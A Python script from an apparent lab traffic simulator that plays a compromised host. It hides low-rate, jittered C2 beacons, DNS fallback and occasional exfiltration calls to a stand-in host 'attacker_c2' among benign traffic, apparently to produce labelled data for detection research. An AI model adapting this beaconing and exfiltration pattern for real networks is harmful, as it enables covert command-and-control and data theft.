"""Compromised host (lab-only): the hard case. Normal benign work to several legitimate
destinations plus low-rate C2 to the attacker, interleaved from one IP. Benign goes to
the legitimate destinations, malicious to the C2, so labelling stays unambiguous. Most
flows in any window are benign and spread across destinations, so the C2 beacon is a
needle in multi-destination noise."""
import os
import socket
import time

from common import net
from roles import behaviors

C2_NAME = os.environ.get("C2_HOST", "attacker_c2")
EVASION = os.environ.get("EVASION", "slow")
DURATION = int(os.environ.get("DURATION_S", "600"))
TARGET_DNS = os.environ.get("TARGET_DNS", "172.30.0.10")
DESTS = behaviors.parse_dests(os.environ.get("BENIGN_DESTS", "target_env:8000,ext1:443,ext2:443"))


def _resolve(name: str, fallback: str) -> str:
    try:
        return socket.gethostbyname(name)
    except OSError:
        return fallback


C2_IP = _resolve(C2_NAME, os.environ.get("C2_DNS", "172.30.0.20"))
SELF_IP = os.environ.get("SELF_IP", "172.30.0.50")


def main() -> None:
    rng = net.seed_from_env()
    end = time.time() + DURATION
    since_beacon = 0.0
    base, _ = behaviors.beacon_interval(EVASION, rng)
    while time.time() < end:
        for _ in range(rng.randint(2, 5)):
            behaviors.benign_poll(DESTS, rng)
            if rng.random() < 0.3:
                behaviors.benign_dns(TARGET_DNS, rng)
            net.jittered_sleep(base_s=rng.choice([3, 5, 8]), jitter_frac=0.5)
            since_beacon += 6
        if since_beacon >= base:
            if behaviors.beacon(C2_NAME, C2_IP, SELF_IP):
                behaviors.dns_fallback(C2_IP, SELF_IP, rng)
            if rng.random() < 0.25:
                behaviors.exfil(C2_NAME, C2_IP, SELF_IP, rng)
            since_beacon = 0.0


if __name__ == "__main__":
    main()
